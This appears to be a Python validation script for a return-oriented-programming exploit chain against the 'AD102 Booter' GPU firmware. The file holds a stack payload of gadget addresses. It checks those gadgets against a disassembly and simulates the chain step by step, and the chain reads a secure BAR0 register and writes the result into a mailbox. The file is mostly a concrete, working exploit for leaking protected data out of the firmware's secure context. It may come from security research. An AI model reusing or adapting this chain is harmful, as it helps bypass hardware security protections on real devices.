#!/usr/bin/env python3
"""Validate the AD102 Booter secure-read-to-mailbox ROP chain."""

from pathlib import Path
import re

ASM = Path(__file__).parents[1] / "root-analysis/ad102/booter_load_dbg_fuc6.asm"
BASE = 0x600
FILL = 0x19C
SOURCE = 0x00820040
DEST = 0x00B60FFC

PAYLOAD = {
    0x1100: 7,
    0xF948: SOURCE,
    0xF950: 0x21B2,
    0xF960: DEST,
    0xF968: 0x265B,
    0xF96C: 0x33FC,
    0xF980: 0x256F,
    0xF984: 0x7A02,
    0xF990: 0x7A02,
    0xF99C: 0x33FC,
    0xF9B0: 0x302F,
    0xF9C0: 0x21B2,
    0xF9D0: 3,
    0xF9D8: 0x33FC,
    0xF9EC: 0x21C0,
    0xF9F0: 0x771E,
}

LINE = re.compile(r"^([0-9a-fA-F]{8}):\s+(?:(?:[0-9a-fA-F]{2})\s+)+\s*(.*)$")
EXPECTED = {
    0x21B2: "mov b32 $r10 $r0",
    0x21BD: "mpopaddret $r3 0x4",
    0x256F: "add $sp -0x4",
    0x265B: "add $sp -0x4",
    0x26A3: "mov b32 $r0 $r10",
    0x26D2: "mov b32 $r10 $r0",
    0x26DD: "mpopaddret $r1 0x4",
    0x33FC: "mov b32 $r11 $r10",
    0x3409: "mpopaddret $r2 0x4",
    0x302F: "mov $r9 $sp",
    0x3046: "mpopaddret $r0 0x8",
    0x7A02: "mov $r9 $sp",
    0x7A1B: "mpopaddret $r0 0x4",
    0x21C0: "add $sp -0x8",
    0x771E: "mov $r14 0xf100",
}

def word(addr): return PAYLOAD.get(addr - BASE, FILL)

def pop(sp, hi, imm):
    regs = {}
    for r in range(hi, -1, -1):
        regs[r] = word(sp); sp += 4
    sp += imm
    ra = word(sp)
    return regs, ra, sp + 4

def main():
    ins = {}
    for line in ASM.read_text().splitlines():
        m = LINE.match(line)
        if m: ins[int(m.group(1), 16)] = " ".join(m.group(2).replace("C  ", "").replace("B ", "").split())
    for a, frag in EXPECTED.items():
        assert frag in ins.get(a, ""), (hex(a), frag, ins.get(a))

    trace=[]; sp=0xFF30
    r,ra,sp=pop(sp,6,4); trace.append(("DMA",ra,sp,r[0])); assert ra==0x21B2 and r[0]==SOURCE
    r,ra,sp=pop(sp,3,4); trace.append(("source elevator",ra,sp,r[0])); assert ra==0x265B and r[0]==DEST
    # Full read returns through the caller word at the current stack pointer.
    ra=word(sp);sp+=4;trace.append(("read return",ra,sp,None));assert ra==0x33FC
    r,ra,sp=pop(sp,2,4);trace.append(("result/dest elevator",ra,sp,None));assert ra==0x256F
    # Full write returns through the next caller word.
    ra=word(sp);sp+=4;trace.append(("write return",ra,sp,None));assert ra==0x7A02
    for label,want in [("eater1",0x7A02),("eater2",0x33FC)]:
        r,ra,sp=pop(sp,0,4);trace.append((label,ra,sp,None));assert ra==want
    r,ra,sp=pop(sp,2,4);trace.append(("tail elevator",ra,sp,None));assert ra==0x302F
    r,ra,sp=pop(sp,0,8);trace.append(("canary eater",ra,sp,None));assert ra==0x21B2
    r,ra,sp=pop(sp,3,4);trace.append(("cleanup elevator 1",ra,sp,r[0]));assert ra==0x33FC and r[0]==3
    r,ra,sp=pop(sp,2,4);trace.append(("cleanup elevator 2",ra,sp,None));assert ra==0x21C0
    ra=word(sp);trace.append(("secure teardown",ra,sp,None));assert ra==0x771E and sp==0xFFF0
    for x in trace: print(x)
    print("PASS: secure BAR0 read -> mailbox write chain validated")

if __name__ == "__main__": main()
